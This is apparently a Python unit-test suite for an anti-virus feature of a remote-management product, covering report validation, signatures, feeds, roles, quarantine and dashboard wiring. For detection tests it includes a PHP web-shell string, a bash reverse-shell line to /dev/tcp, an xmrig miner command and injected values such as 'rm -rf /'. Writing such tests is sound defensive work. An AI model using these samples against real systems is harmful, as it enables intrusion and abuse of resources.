"""HyperX Anti-Virus (HX ANTIVIRUS 1.0): the receiver's validation, the server store (policy, signatures, ingest,
notices, publish, dashboard changes), roles, HyperX Command's ticket checks, the Linux engine's pure parts and the
dashboard wiring."""
import hashlib, importlib, importlib.util, json, os, pathlib, re, shutil, tempfile, unittest
from unittest import mock
from helpers import ROOT
import hxrbac

NOW = 1.8e9
ME = 'secops @ 192.0.2.10'


def load(rel, name):
    spec = importlib.util.spec_from_file_location(name, ROOT / rel)
    m = importlib.util.module_from_spec(spec); spec.loader.exec_module(m); return m


p = load('src/ops/sentinel/protocol.py', 'protocol_av')
agent = load('src/agent-release/linux-agent.py', 'linux_agent_av')


def event(**kw):
    e = dict(id='a' * 32, at=NOW - 60, type='file', severity='high', rule='hx-webshell-php', name='PHP web shell', path='/var/www/html/x.php',
             sha256='b' * 64, size=120, user='www-data', action='quarantined', technique='T1505.003')
    e.update(kw)
    return e


def report(**kw):
    d = dict(mode='av', host='FS01', kind='linux', version='1.7.0', sampled=NOW,
             state=dict(engine='running', realtime=True, behavior=True, canaries_on=True, block_exec=True, signatures='0123456789abcdef01234567',
                        hashes=10, rules=9, behaviors=7, quarantine=[dict(id='a' * 32, path='/var/www/html/x.php', sha256='b' * 64, size=120, at=NOW, name='PHP web shell')]),
             events=[event()])
    d.update(kw)
    return d


class Receiver(unittest.TestCase):
    def test_valid_report(self):
        d = p.validate(report(), 'FS01', 'linux', NOW)
        self.assertEqual((d['mode'], d['state']['engine'], d['state']['realtime'], len(d['events'])), ('av', 'running', True, 1))
        self.assertEqual(d['events'][0]['technique'], 'T1505.003')
        self.assertEqual(d['state']['quarantine'][0]['id'], 'a' * 32)

    def test_refuses_and_drops(self):
        with self.assertRaises(ValueError):
            p.validate(report(kind='macos'), 'FS01', 'macos', NOW)
        with self.assertRaises(ValueError):
            p.validate(report(state='running'), 'FS01', 'linux', NOW)
        with self.assertRaises(ValueError):
            p.validate(report(events=[event()] * 301), 'FS01', 'linux', NOW)
        bad = [event(id='nope'), event(type='rootkit'), event(severity='urgent'), event(sha256='zz'), event(technique='T1; rm -rf /')]
        self.assertEqual(p.validate(report(events=bad + [event(id='c' * 32)]), 'FS01', 'linux', NOW)['events'][0]['id'], 'c' * 32)
        d = p.validate(report(events=[event(action='launched missiles', name='x' * 999, path='\x00/etc')]), 'FS01', 'linux', NOW)
        self.assertEqual(d['events'][0]['action'], 'alerted')
        self.assertLessEqual(len(d['events'][0]['name']), 160)
        self.assertEqual(p.validate(report(state=dict(engine='hacked')), 'FS01', 'linux', NOW)['state']['engine'], 'error')

    def test_receiver_route(self):
        r = (ROOT / 'src/ops/sentinel/receiver.py').read_text()
        self.assertIn("r.get('mode')=='av_status'", r)
        self.assertIn("{'mode','host','kind','have'}", r)


class Store(unittest.TestCase):
    def setUp(self):
        self.d = pathlib.Path(tempfile.mkdtemp())
        env = {'HX_AV_DB': str(self.d / 'av.sqlite3'), 'HX_AV_SENTINEL': str(self.d / 'sentinel'), 'HX_AV_FEEDS': str(self.d / 'feeds.json')}
        with mock.patch.dict(os.environ, env):
            import sys
            sys.modules.pop('hxav', None)
            self.av = importlib.import_module('hxav')
        (self.d / 'sentinel/.ssh').mkdir(parents=True)
        keys = ''.join('command="/opt/hyperx-rmm/sentinel/receiver.py report %s %s" ssh-ed25519 AAAA%d\n' % (h, k, i)
                       for i, (h, k) in enumerate((('FS01', 'linux'), ('WS-101', 'windows'), ('MAC-01', 'macos'))))
        (self.d / 'sentinel/.ssh/authorized_keys').write_text(keys)
        (self.d / 'sentinel/inbox/av').mkdir(parents=True)

    def tearDown(self):
        shutil.rmtree(self.d, ignore_errors=True)

    def drop(self, d):
        v = p.validate(d, d['host'], d['kind'], NOW)
        (self.av.INBOX / ('%s.%015.4f.x.json' % (d['host'], NOW))).write_text(json.dumps(v))

    def test_policy_is_checked(self):
        av = self.av
        self.assertFalse(av.policy()['enabled'])
        for bad in ({'enabled': 'yes'}, {'platforms': ['macos']}, {'schedule_hour': 24}, {'exclude_paths': ['relative/path']},
                    {'exclude_processes': ['bad;name']}, {'isolation_allow': ['not an address']}, {'unknown': 1}, {'notify': 'loud'}):
            with self.assertRaises(av.Error, msg=bad):
                av.clean_policy(bad)
        p2 = av.clean_policy({'enabled': True, 'exclude_paths': ['/srv/db', 'D:\\SQL'], 'isolation_allow': ['192.0.2.0/24'], 'exclude_processes': ['Backup.exe']})
        self.assertEqual((p2['enabled'], p2['exclude_processes']), (True, ['backup.exe']))
        self.assertNotIn('retention_days', av.device_policy(p2))

    def test_rules_are_checked(self):
        av = self.av
        good = {'kind': 'content', 'id': 'acme-shell', 'name': 'ACME shell', 'severity': 'high', 'strings': [{'t': 'acme_backdoor('}, {'h': '4d 5a 90 00'}], 'min': 2, 'ext': ['php']}
        kind, body = av.clean_rule(good)
        self.assertEqual((kind, body['ext'], body['strings'][1]), ('content', ['.php'], {'h': '4d5a9000'}))
        for bad in (dict(good, id='hx-mine'), dict(good, id='A B'), dict(good, min=3), dict(good, strings=[{'t': 'ab'}]),
                    {'kind': 'behavior', 'id': 'x1', 'name': 'x', 'severity': 'high', 'platform': 'linux', 'pattern': '(?P<n>x)'},
                    {'kind': 'behavior', 'id': 'x1', 'name': 'x', 'severity': 'high', 'platform': 'linux', 'pattern': '(['}):
            with self.assertRaises(av.Error, msg=bad):
                av.clean_rule(bad)

    def test_bundle(self):
        av = self.av
        av.apply('hash_add', {'hashes': ['c' * 64, 'd' * 64], 'name': 'Loader', 'severity': 'critical'}, ME)
        av.apply('allow_add', {'sha256': 'd' * 64, 'note': 'ours'}, ME)
        with self.assertRaises(av.Error):
            av.apply('allow_add', {'sha256': av.EICAR_SHA256}, ME)
        with self.assertRaises(av.Error):
            av.apply('rule_switch', {'id': 'eicar-test', 'enabled': False}, ME)
        av.apply('rule_switch', {'id': 'mimikatz', 'enabled': False}, ME)
        with av.db() as c:
            b = av.bundle(c)
        self.assertIn(av.EICAR_SHA256, b['hashes'])
        self.assertIn('c' * 64, b['hashes'])
        self.assertNotIn('d' * 64, b['hashes'])   # allowed wins
        self.assertEqual(b['names'][b['hashes']['c' * 64]], ['Loader', 'critical'])
        ids = {r['id'] for r in b['rules']}
        self.assertIn('hx-eicar-test', ids)
        self.assertNotIn('hx-mimikatz', ids)
        self.assertRegex(b['revision'], r'^[0-9a-f]{24}$')
        self.assertEqual(hashlib.sha256(av.EICAR.encode()).hexdigest(), av.EICAR_SHA256)

    def test_ingest_announce_and_work(self):
        av = self.av
        av.apply('policy', {'policy': {'enabled': True}}, ME)
        self.drop(report())
        self.drop(report(host='GHOST', events=[event(id='e' * 32)]))   # not enrolled: dropped
        new = av.ingest(NOW)
        self.assertEqual([r['id'] for r in new], ['a' * 32])
        self.assertEqual(list(av.INBOX.glob('*.json')), [])
        sent, hooks = [], []
        self.assertEqual(av.announce(NOW, send=lambda *a: sent.append(a), emit=lambda *a: hooks.append(a)), 1)
        self.assertEqual(av.announce(NOW, send=lambda *a: sent.append(a), emit=lambda *a: hooks.append(a)), 0)   # once only
        self.assertIn('FS01', sent[0][0])
        self.assertEqual((hooks[0][0], hooks[0][2]), ('av.detection', ['FS01']))
        snap = av.snapshot(now=NOW)
        fs = next(d for d in snap['devices'] if d['host'] == 'FS01')
        self.assertEqual((fs['status'], fs['open']), ('protected', {'high': 1}))
        self.assertEqual(next(d for d in snap['devices'] if d['host'] == 'MAC-01')['status'], 'unsupported')
        self.assertEqual(next(d for d in snap['devices'] if d['host'] == 'WS-101')['status'], 'waiting')
        self.assertEqual((snap['kpi']['open'], snap['detections'][0]['quarantined']), (1, 1))
        self.assertEqual(av.snapshot(hosts={'WS-101'}, now=NOW)['detections'], [])   # scoped viewers see only their devices
        av.apply('false_positive', {'host': 'FS01', 'id': 'a' * 32, 'allow': True}, ME)
        d = av.detection('FS01', 'a' * 32)
        self.assertEqual(d['state'], 'false_positive')
        self.assertIn('allowed', d['history'][-1]['text'])
        with av.db() as c:
            self.assertNotIn('b' * 64, av.bundle(c)['hashes'])
            self.assertIn('b' * 64, av.bundle(c)['allow'])
        with self.assertRaises(av.Error):
            av.apply('resolve', {'host': 'FS01', 'id': 'f' * 32}, ME)
        # A later report whose quarantine list no longer has the file clears the flag.
        self.drop(report(sampled=NOW + 10, state=dict(report()['state'], quarantine=[]), events=[]))
        av.ingest(NOW + 20)
        self.assertEqual(av.lookup('FS01', 'a' * 32)['quarantined'], 0)

    def test_publish(self):
        av = self.av
        av.publish(NOW)
        off = json.loads((av.OUT / 'FS01.json').read_text())
        self.assertEqual((off['enabled'], 'policy' in off), (False, False))
        av.apply('policy', {'policy': {'enabled': True, 'platforms': ['linux']}}, ME)
        n, rev, count = av.publish(NOW)
        self.assertEqual(n, 3)
        fs = json.loads((av.OUT / 'FS01.json').read_text())
        self.assertEqual((fs['enabled'], fs['signatures']), (True, rev))
        self.assertNotIn('feed_max', fs['policy'])
        self.assertFalse(json.loads((av.OUT / 'WS-101.json').read_text())['enabled'])
        self.assertEqual(json.loads((av.OUT / 'signatures.json').read_text())['revision'], rev)
        (av.OUT / 'OLD-01.json').write_text('{}')
        av.publish(NOW)
        self.assertFalse((av.OUT / 'OLD-01.json').exists())

    def test_feeds(self):
        av = self.av
        out = av.apply('feeds', {'feeds': [{'name': 'bazaar', 'url': 'https://feeds.example.com/sha256.txt', 'hours': 6, 'header_name': 'Auth-Key', 'header_value': 'k1'}]}, ME)['feeds']
        self.assertEqual((out[0]['header_set'], 'header_value' in out[0]), (True, False))
        self.assertEqual(os.stat(av.FEEDS).st_mode & 0o777, 0o600)
        av.apply('feeds', {'feeds': [{'name': 'bazaar', 'url': 'https://feeds.example.com/sha256.txt', 'hours': 6, 'header_name': 'Auth-Key', 'header_value': ''}]}, ME)
        self.assertEqual(av.feeds_load()['feeds'][0]['header_value'], 'k1')   # kept when left empty
        with self.assertRaises(av.Error):
            av.apply('feeds', {'feeds': [{'name': 'x', 'url': 'http://feeds.example.com/a'}]}, ME)
        text = '# comment\n' + 'e' * 64 + '\n"' + 'f' * 64 + '","x"\nnot a hash\n' + 'E' * 64 + '\nfile.exe,' + '1' * 64 + '\n'
        self.assertEqual(av.parse_feed(text, 100), ['e' * 64, 'f' * 64])   # only the first column counts
        for page in ('<html><body>' + 'a' * 64 + '</body></html>', '{"sha256": "' + 'a' * 64 + '"}', '[\n"' + 'a' * 64 + '"]'):
            with self.assertRaises(av.Error):
                av.parse_feed(page, 100)
        got = av.refresh_feeds(NOW, fetch=lambda f: text, force=True)
        self.assertTrue(got)
        with av.db() as c:
            self.assertIn('f' * 64, av.bundle(c)['hashes'])


    def test_feed_guards(self):
        av = self.av
        av.apply('feeds', {'feeds': [{'name': 'bazaar', 'url': 'https://feeds.example.com/sha256.txt', 'hours': 6}]}, ME)
        first = '\n'.join('%064x' % i for i in range(1, 201))
        self.assertEqual(av.refresh_feeds(NOW, fetch=lambda f: first, force=True), {'bazaar': 200})
        other = '\n'.join('%064x' % i for i in range(1000, 1200))   # a feed that suddenly lists other files
        self.assertIn('Refused', av.refresh_feeds(NOW, fetch=lambda f: other, force=True)['bazaar'])
        with av.db() as c:
            self.assertEqual(c.execute("SELECT count(*) FROM hashes WHERE source='feed:bazaar' AND sha256=?", ('%064x' % 1,)).fetchone()[0], 1)
        # Redirects are refused (they could carry the API key to another host).
        h = av._NoRedirect()
        with self.assertRaises(av.Error):
            h.redirect_request(None, None, 302, 'Found', {}, 'http://elsewhere.example.com/')

    def test_rule_safety(self):
        av = self.av
        b = {'kind': 'behavior', 'id': 'x1', 'name': 'x', 'severity': 'high', 'platform': 'linux'}
        for pat in ('.', '.*', 'bash', 'sshd', '(a+)+b', '(\\w+\\s?)*$', 'python3'):
            with self.assertRaises(av.Error, msg=pat):
                av.clean_rule(dict(b, pattern=pat))
        self.assertEqual(av.clean_rule(dict(b, pattern=r'rclone(\.exe)?\s+(copy|sync)\s'))[0], 'behavior')
        for pat in ('svchost', 'powershell', 'exe'):
            with self.assertRaises(av.Error, msg=pat):
                av.clean_rule(dict(b, platform='windows', pattern=pat))
        c = {'kind': 'content', 'id': 'c1', 'name': 'x', 'severity': 'high'}
        for strings in ([{'t': 'This program cannot be run'}], [{'t': '<?php'}], [{'h': '4d5a9000'}], [{'t': 'kernel32.dll', 'i': True}]):
            with self.assertRaises(av.Error, msg=strings):
                av.clean_rule(dict(c, strings=strings))
        for r in av.BUILTIN_BEHAVIORS:   # the built-in rules pass the same checks
            self.assertFalse(av.NESTED.search(r['pattern']), r['id'])
            self.assertFalse([x for x in av.BENIGN[r['platform']] if re.search(r['pattern'], x.lower())], r['id'])
        self.assertEqual(av.DEFAULTS['isolation_failsafe_minutes'], 240)


class Roles(unittest.TestCase):
    def test_classify(self):
        path = '/updates/command/av/api/request'
        self.assertEqual(hxrbac.classify('command', path, {'action': 'scan', 'host': 'FS01'}), ('av.respond', ['FS01']))
        self.assertEqual(hxrbac.classify('command', path, {'action': 'isolate', 'host': 'FS01'}), ('av.respond', ['FS01']))
        self.assertEqual(hxrbac.classify('command', path, {'action': 'policy'}), ('av.manage', []))
        self.assertEqual(hxrbac.classify('command', path, {'action': 'feeds'}), ('admin', []))
        self.assertEqual(hxrbac.classify('command', path, {'action': 'live', 'host': 'FS01'}), ('av', ['FS01']))
        self.assertEqual(hxrbac.classify('command', path, {'action': 'whatever'}), ('settings', []))
        self.assertEqual(hxrbac.classify('command', path, None), ('settings', []))
        self.assertIn('av.respond', hxrbac.APPROVABLE)
        self.assertIn('av.manage', hxrbac.APPROVABLE)
        kill = {'kind': 'behavior', 'id': 'x1', 'kill': True}
        self.assertEqual(hxrbac.classify('command', path, {'action': 'rule_save', 'rule': kill}), ('admin', []))
        self.assertEqual(hxrbac.classify('command', path, {'action': 'rule_save', 'rule': dict(kill, kill=False)}), ('av.manage', []))
        self.assertEqual(hxrbac.classify('command', path, {'action': 'rule_save', 'rule': {'kind': 'content'}}), ('av.manage', []))
        self.assertIn('Anti-Virus response', (ROOT / 'docs/ROLES.md').read_text())


class Command(unittest.TestCase):
    def setUp(self):
        import antivirus
        self.a = antivirus

    def test_wires(self):
        a, t = self.a, 'f' * 32
        for ok in ('av_status', 'av_update', 'av_scan:%s:quick' % t, 'av_file:%s:kill:%s' % (t, 'a' * 32), 'av_isolate:%s:off' % t):
            self.assertTrue(a.wire_ok(ok), ok)
        for bad in ('av_scan:%s:deep' % t, 'av_file:%s:exec:%s' % (t, 'a' * 32), 'av_file:%s:delete:/etc/passwd' % t, 'av_isolate:%s:on;x' % t, 'av_shell'):
            self.assertFalse(a.wire_ok(bad), bad)
        with mock.patch('hxsettings.protected', return_value=False):
            self.assertTrue(a.allowed('FS01', 'linux', 'av_isolate:%s:on' % t))
            self.assertFalse(a.allowed('MAC-01', 'macos', 'av_scan:%s:quick' % t))
        with mock.patch('hxsettings.protected', return_value=True):
            self.assertFalse(a.allowed('FS01', 'linux', 'av_isolate:%s:on' % t))
            self.assertTrue(a.allowed('FS01', 'linux', 'av_scan:%s:quick' % t))
        self.assertTrue(a.version_ok('1.8.0') and a.version_ok('1.10.2'))
        self.assertFalse(a.version_ok('1.7.0') or a.version_ok(None) or a.version_ok('x'))

    def test_redact_and_wiring(self):
        d = self.a.redact({'action': 'feeds', 'feeds': [{'name': 'x', 'header_value': 'secret'}]})
        self.assertEqual(d['feeds'][0]['header_value'], '(set)')
        c = (ROOT / 'src/command/command.py').read_text()
        self.assertIn("if action.startswith('av_'):return antivirus.allowed", c)
        self.assertIn("antivirus.web(", c)
        self.assertIn("antivirus.start(", c)
        self.assertIn('-/var/lib/hyperx-rmm/av', (ROOT / 'packaging/systemd/hxcommand.service').read_text())


class LinuxEngine(unittest.TestCase):
    def setUp(self):
        self.d = pathlib.Path(tempfile.mkdtemp())
        self.patch = mock.patch.object(agent, 'AV', self.d / 'av')
        self.patch.start()
        agent.AV_CACHE.clear()
        import hxav
        with mock.patch.object(hxav, 'DB', self.d / 'none.sqlite3'):
            with hxav.db() as c:
                self.bundle = hxav.bundle(c, hxav.DEFAULTS)
        self.sigs = agent.AvSigs(self.bundle)
        self.pol = {'max_file_mb': 64, 'exclude_paths': [str(self.d / 'skip')]}

    def tearDown(self):
        self.patch.stop()
        shutil.rmtree(self.d, ignore_errors=True)

    def test_actions(self):
        t = 'f' * 32
        self.assertTrue(agent.valid_action('av_scan:%s:full' % t))
        self.assertTrue(agent.valid_action('av_file:%s:quarantine:%s' % (t, 'a' * 32)))
        self.assertFalse(agent.valid_action('av_file:%s:quarantine:../../x' % t))
        self.assertTrue(agent.valid_action('av_status') and agent.valid_action('av_update'))

    def test_detects(self):
        import hxav
        (self.d / 'eicar.com').write_text(hxav.EICAR)
        (self.d / 'shell.php').write_text('<?php if(isset($_REQUEST["c"])){ system($_REQUEST["c"]); } eval(base64_decode($_POST["x"])); ?>')
        (self.d / 'notes.txt').write_text('nothing to see here\n' * 50)
        (self.d / 'skip').mkdir(); (self.d / 'skip/eicar.com').write_text(hxav.EICAR)
        self.assertEqual(agent.av_check_file(str(self.d / 'eicar.com'), self.sigs, self.pol)[2]['rule'], 'hash')
        self.assertIsNotNone(agent.av_check_file(str(self.d / 'shell.php'), self.sigs, self.pol)[2])
        self.assertIsNone(agent.av_check_file(str(self.d / 'notes.txt'), self.sigs, self.pol)[2])
        self.assertIsNone(agent.av_check_file(str(self.d / 'skip/eicar.com'), self.sigs, self.pol))   # excluded
        os.symlink(self.d / 'eicar.com', self.d / 'link.com')
        self.assertIsNone(agent.av_check_file(str(self.d / 'link.com'), self.sigs, self.pol))   # never follows a link

    def test_behaviours(self):
        hit = lambda cmd: next((b['id'] for b in self.sigs.behaviors if b['rx'].search(cmd)), None)
        self.assertEqual(hit('bash -i >& /dev/tcp/192.0.2.5/4444 0>&1') is not None, True)
        self.assertEqual(hit('/tmp/xmrig --donate-level 1 -o pool.example.com:3333') is not None, True)
        self.assertIsNone(hit('/usr/bin/rsync -a /srv/data backup.example.com:/data'))
        self.assertIsNone(hit('systemctl restart nginx'))

    def test_quarantine_and_restore(self):
        f = self.d / 'bad.sh'
        f.write_bytes(b'#!/bin/sh\necho bad\n'); os.chmod(f, 0o750)
        sha = hashlib.sha256(f.read_bytes()).hexdigest()
        meta = agent.av_quarantine(str(f), 'a' * 32, 'Test', sha)
        self.assertFalse(f.exists())
        self.assertNotIn(b'echo bad', (self.d / 'av/quarantine' / ('a' * 32 + '.bin')).read_bytes())   # encoded at rest
        self.assertEqual([x['id'] for x in agent.av_quarantine_list()], ['a' * 32])
        self.assertEqual(meta['sha256'], sha)
        out = agent.av_restore('a' * 32)
        self.assertEqual((f.read_bytes(), os.stat(f).st_mode & 0o777, out['sha256']), (b'#!/bin/sh\necho bad\n', 0o750, sha))
        self.assertIn(sha, agent.AvSigs(self.bundle).allow)   # restored files are allowed on this device
        with self.assertRaises(ValueError):
            agent.av_quarantine('/proc/self/status', 'b' * 32, 'x')
        f.write_bytes(b'changed')
        with self.assertRaises(ValueError):
            agent.av_quarantine(str(f), 'c' * 32, 'x', sha)   # the file changed since it was detected

    def test_link_swaps_are_refused(self):
        # A local user owns /tmp/d, gets a file in it detected, then swaps the folder for a link to somewhere else.
        import hxav
        victim = self.d / 'etc'; victim.mkdir()
        (victim / 'shadow').write_text(hxav.EICAR)   # same bytes, so only the path check can stop it
        user = self.d / 'tmp'; user.mkdir()
        (user / 'd').mkdir(); (user / 'd/shadow').write_text(hxav.EICAR)
        sha = hashlib.sha256(hxav.EICAR.encode()).hexdigest()
        shutil.rmtree(user / 'd'); os.symlink(victim, user / 'd')
        with self.assertRaises(ValueError):
            agent.av_quarantine(str(user / 'd/shadow'), 'a' * 32, 'x', sha)
        self.assertTrue((victim / 'shadow').exists())
        with self.assertRaises(ValueError):   # not a plain path
            agent.av_quarantine(str(user) + '/x/../d/shadow', 'a' * 32, 'x', sha)
        # Restore into a folder that became a link writes nothing.
        os.unlink(user / 'd'); (user / 'd').mkdir()
        f = user / 'd/evil.sh'; f.write_bytes(b'#!/bin/sh\nid\n')
        sha2 = hashlib.sha256(f.read_bytes()).hexdigest()
        agent.av_quarantine(str(f), 'b' * 32, 'x', sha2)
        shutil.rmtree(user / 'd'); os.symlink(victim, user / 'd')
        with self.assertRaises(ValueError):
            agent.av_restore('b' * 32)
        self.assertFalse((victim / 'evil.sh').exists())
        self.assertEqual([x['id'] for x in agent.av_quarantine_list()], ['b' * 32])   # kept in quarantine
        # The file is deleted only while it is still the one that was read.
        os.unlink(user / 'd'); (user / 'd').mkdir(); g = user / 'd/g.sh'; g.write_text('x' * 10)
        dfd, name, st, _, _ = agent.av_take_file(str(g), hashlib.sha256(b'x' * 10).hexdigest())
        try:
            os.rename(g, user / 'd/old.sh'); g.write_text('y' * 10)   # replaced (the old file still exists)
            with self.assertRaises(ValueError):
                agent.av_unlink_same(dfd, name, st)
        finally:
            os.close(dfd)
        self.assertTrue(g.exists())

    def test_never_touches_critical_programs(self):
        self.assertTrue(agent.av_protected(agent.sys.executable))
        self.assertTrue(agent.av_protected('/usr/bin/python3'))
        self.assertTrue(agent.av_protected('/etc/passwd'))
        self.assertTrue(agent.av_protected('/opt/hyperx-agent/agent.py'))
        self.assertFalse(agent.av_protected(str(self.d / 'x.sh')))
        with self.assertRaises(ValueError):
            agent.av_quarantine(os.path.realpath(agent.sys.executable), 'c' * 32, 'x')
        with self.assertRaises(ValueError):
            agent.av_kill(os.getpid(), agent.av_pstart(os.getpid()))
        with mock.patch.object(agent, 'av_proc_info', return_value={'exe': '/usr/sbin/sshd', 'args': ['/usr/sbin/sshd', '-D']}):
            self.assertFalse(agent.av_killable(12345))
        with mock.patch.object(agent, 'av_proc_info', return_value={'exe': '/usr/bin/python3', 'args': ['/usr/bin/python3', '/opt/hyperx-agent/agent.py', 'heartbeat']}):
            self.assertFalse(agent.av_killable(12345))
        with mock.patch.object(agent, 'av_proc_info', return_value={'exe': '/usr/bin/bash', 'args': ['bash', '-i']}):
            self.assertTrue(agent.av_killable(12345))   # a reverse shell in bash can still be ended

    def test_isolation_rules(self):
        s = agent.av_nft_script(['192.0.2.1'], ['2001:db8::1'], ['192.0.2.53'])
        self.assertIn('policy drop', s)
        self.assertIn('elements = { 192.0.2.1 }', s)
        self.assertIn('elements = { 2001:db8::1 }', s)
        self.assertIn('iif lo accept', s)
        self.assertEqual(s.count('priority -300'), 3)


class WindowsAgent(unittest.TestCase):
    def test_handles_and_order(self):
        w = (ROOT / 'src/agent-release/windows-agent.ps1').read_text()
        self.assertNotIn('DeleteAtReboot', w)
        self.assertIn('static void DeleteByHandle', w)
        self.assertIn('Same(h, full)', w)
        self.assertNotIn("[IO.File]::Delete($full)", w)
        # The consent prompt (HX HELP) is defined before the command worker runs.
        self.assertLess(w.index('function Invoke-HxConsentAsk'), w.index("if($Mode -eq 'command'){"))
        self.assertLess(w.index('function Write-HxHelpPrivate'), w.index("if($Mode -eq 'command'){"))


class Dashboard(unittest.TestCase):
    def test_wiring(self):
        html = (ROOT / 'src/ops/web/index.html').read_text()
        self.assertIn('<div id="hd-laps"></div><div id="hd-av"></div>', html)
        self.assertIn('src="/av.js', html)
        group = re.search(r'<div class="hx-group-content" id="hx-group-protection">(.*?)</div></div></div>', html).group(1)
        self.assertIn('<a href="#antivirus" data-tab="antivirus"><span>HyperX Anti-Virus</span></a>', group)
        page = re.search(r'<section id="antivirus".*?</section>', html).group(0)
        self.assertEqual(page.count('class="pagehead"'), 1)   # one header card only
        self.assertEqual(page.count('<h1>'), 1)
        ops = (ROOT / 'src/ops/ops4.py').read_text()
        self.assertIn("FILES['/av.js']", ops)
        self.assertIn("FILES['/av.css']", ops)
        self.assertTrue((ROOT / 'docs/ANTIVIRUS.md').exists())
        self.assertTrue(os.access(ROOT / 'packaging/bin/hxav', os.X_OK))

    def test_frontend_shows_device_text_as_text(self):
        js = (ROOT / 'src/ops/web/av.js').read_text()
        for bad in ('innerHTML', 'insertAdjacentHTML', 'outerHTML', 'eval('):
            self.assertNotIn(bad, js)
        self.assertIn("'X-HX-AV': '1'", js)
        self.assertIn('data-hx-change', js)
        # Response actions name a detection, never a path.
        self.assertFalse(re.search(r"action: 'respond'[^}]*path", js))


if __name__ == '__main__':
    unittest.main()
